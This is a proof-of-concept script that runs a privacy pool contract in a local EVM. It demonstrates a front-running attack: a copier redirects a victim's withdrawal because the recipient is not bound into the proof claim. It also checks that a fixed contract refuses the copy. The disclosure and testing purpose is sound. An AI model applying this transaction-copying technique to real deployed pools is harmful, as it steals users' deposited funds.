// Proof of concept: PqPrivacyPool8288 does not bind feeRecipient into the DepClaim96 claim, so a copied spend
// can redirect the withdrawn value. Runs the pool's real source in an in-process Cancun EVM.
import { createRequire } from 'module'; import fs from 'fs';
const require = createRequire(import.meta.url);
const solc = require('solc');
const { ethers } = require('ethers');
const { VM } = await import('@ethereumjs/vm');
const { Common, Chain, Hardfork } = await import('@ethereumjs/common');
const { Address, Account, hexToBytes, bytesToHex } = await import('@ethereumjs/util');

const files = ['PqPrivacyPool8288.sol', 'PqPrivacyPool8288Fixed.sol', 'Harness.sol'];
const out = JSON.parse(solc.compile(JSON.stringify({ language: 'Solidity',
  sources: Object.fromEntries(files.map((f) => [f, { content: fs.readFileSync('src/' + f, 'utf8') }])),
  settings: { evmVersion: 'cancun', viaIR: true, optimizer: { enabled: true, runs: 200 }, outputSelection: { '*': { '*': ['abi', 'evm.bytecode.object'] } } } })));
const errs = (out.errors || []).filter((e) => e.severity === 'error'); if (errs.length) throw new Error(errs.map((e) => e.formattedMessage).join('\n'));
const art = (f, n) => ({ abi: out.contracts[f][n].abi, bin: '0x' + out.contracts[f][n].evm.bytecode.object });

const common = new Common({ chain: Chain.Mainnet, hardfork: Hardfork.Cancun });
const vm = await VM.create({ common });
const addr = (n) => new Address(hexToBytes('0x' + n.toString(16).padStart(40, '0')));
const ALICE = addr(0xa11ce), MALLORY = addr(0xbad), DEPLOYER = addr(0xd0);
for (const a of [ALICE, MALLORY, DEPLOYER]) await vm.stateManager.putAccount(a, Account.fromAccountData({ balance: 10n ** 21n }));
const bal = async (a) => (await vm.stateManager.getAccount(a))?.balance ?? 0n;

async function tx(from, to, data, value = 0n) {           // one transaction: transient storage starts empty
  vm.evm.transientStorage.clear?.();
  const r = await vm.evm.runCall({ caller: from, to, data: hexToBytes(data), value, gasLimit: 30_000_000n, origin: from });
  return r;
}
async function deploy(a, args = []) {
  const data = a.bin + new ethers.Interface(a.abi).encodeDeploy(args).slice(2);
  const r = await tx(DEPLOYER, undefined, data);
  if (r.execResult.exceptionError) throw new Error('deploy failed');
  return r.createdAddress;
}
const revertName = (r, ifaces) => { const d = bytesToHex(r.execResult.returnValue); for (const i of ifaces) { try { const e = i.parseError(d); if (e) return e.name; } catch {} } return d === '0x' ? 'revert' : d.slice(0, 10); };

async function scenario(poolArt, fixed) {
  const verifier = await deploy(art('Harness.sol', 'MockVerifier'));
  const settler = await deploy(art('Harness.sol', 'Settler'));
  const VK = ethers.keccak256(ethers.toUtf8Bytes('privacy-circuit-vk'));
  const pool = await deploy(poolArt, [verifier.toString(), VK]);
  const P = new ethers.Interface(poolArt.abi), V = new ethers.Interface(art('Harness.sol', 'MockVerifier').abi), S = new ethers.Interface(art('Harness.sol', 'Settler').abi);
  const call = async (from, to, iface, fn, args, value = 0n) => tx(from, to, iface.encodeFunctionData(fn, args), value);
  const view = async (to, iface, fn, args) => iface.decodeFunctionResult(fn, bytesToHex((await call(DEPLOYER, to, iface, fn, args)).execResult.returnValue));

  // Alice deposits 1 ETH; the root after her deposit is the one her spend proves membership in.
  await call(ALICE, pool, P, 'deposit', [ethers.keccak256('0x01')], 10n ** 18n);
  const root = (await view(pool, P, 'currentRoot', []))[0], epoch = (await view(pool, P, 'currentEpoch', []))[0];
  const nf0 = ethers.keccak256('0x10'), nf1 = ethers.keccak256('0x11'), cm0 = ethers.keccak256('0x20'), cm1 = ethers.keccak256('0x21');
  const fee = 10n ** 18n;
  const claimArgs = fixed ? [root, nf0, nf1, cm0, cm1, fee, epoch, ALICE.toString()] : [root, nf0, nf1, cm0, cm1, fee, epoch];
  const claim96 = (await view(pool, P, 'encodeSpendDepClaim96', claimArgs))[0];
  const depsHash = ethers.keccak256(claim96);
  const proof = '0x' + 'ab'.repeat(64);                    // the batch proof Alice's prover produced for depsHash
  await call(DEPLOYER, verifier, V, 'register', [depsHash, proof]);

  const spend = (recipient) => P.encodeFunctionData('spend2In2Out', [root, nf0, nf1, cm0, cm1, fee, epoch, recipient, true, '0x', '0x']);
  const aliceTx = S.encodeFunctionData('settle', [verifier.toString(), depsHash, proof, pool.toString(), spend(ALICE.toString())]);
  // Mallory sees aliceTx in the mempool, copies every argument, changes only the recipient, and pays more gas.
  const malloryTx = S.encodeFunctionData('settle', [verifier.toString(), depsHash, proof, pool.toString(), spend(MALLORY.toString())]);

  const a0 = await bal(ALICE), m0 = await bal(MALLORY);
  const rm = await tx(MALLORY, settler, malloryTx);
  const ra = await tx(ALICE, settler, aliceTx);
  return {
    mallory: rm.execResult.exceptionError ? 'reverted: ' + revertName(rm, [P, V]) : 'succeeded',
    alice: ra.execResult.exceptionError ? 'reverted: ' + revertName(ra, [P, V]) : 'succeeded',
    malloryGain: ethers.formatEther((await bal(MALLORY)) - m0), aliceGain: ethers.formatEther((await bal(ALICE)) - a0),
    settleGas: Number((rm.execResult.exceptionError ? ra : rm).execResult.executionGasUsed),
  };
}

const pinned = await scenario(art('PqPrivacyPool8288.sol', 'PqPrivacyPool8288'), false);
const fixed = await scenario(art('PqPrivacyPool8288Fixed.sol', 'PqPrivacyPool8288Fixed'), true);
console.log(JSON.stringify({ pinned, fixed }, null, 1));
const ok = pinned.mallory === 'succeeded' && pinned.malloryGain === '1.0' && pinned.alice.includes('NullifierAlreadySpent')
  && fixed.mallory.includes('ClaimNotApproved') && fixed.alice === 'succeeded' && fixed.aliceGain === '1.0';
console.log(ok ? 'PoC: pinned pool pays the copier, recipient-bound pool refuses him and pays Alice' : 'PoC FAILED');
process.exit(ok ? 0 : 1);
